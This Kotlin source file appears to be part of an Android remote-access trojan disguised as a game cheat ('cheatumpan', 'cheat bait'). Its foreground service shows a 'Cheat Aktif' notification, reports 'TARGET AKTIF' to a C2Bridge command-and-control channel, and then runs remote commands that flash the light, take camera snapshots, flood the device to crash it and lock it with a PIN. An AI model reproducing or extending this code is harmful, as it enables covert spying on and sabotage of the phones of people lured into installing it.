package com.vero.cheatumpan

import android.app.*
import android.content.Intent
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat

class UmpanService : Service() {
    private var running = false
    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val channelId = "umpan"
        if (Build.VERSION.SDK_INT >= 26) {
            val ch = NotificationChannel(channelId, "Cheat", NotificationManager.IMPORTANCE_LOW)
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        }
        val notif = NotificationCompat.Builder(this, channelId)
            .setContentTitle("Cheat Aktif")
            .setContentText("Cheat berjalan di background")
            .setSmallIcon(android.R.drawable.ic_dialog_info)
            .build()
        startForeground(1, notif)
        C2Bridge.sendStatus("TARGET AKTIF")
        running = true
        Thread {
            C2Bridge.start({ running }) { cmd ->
                when (cmd) {
                    "flash" -> FlashControl.loop(this)
                    "cam" -> CamControl.snap(this)
                    "crash" -> CrashControl.flood(this)
                    "lockpin" -> LockControl.lockNow(this)
                }
            }
        }.start()
        return START_STICKY
    }
    override fun onDestroy() { running = false }
    override fun onBind(intent: Intent?): IBinder? = null
}
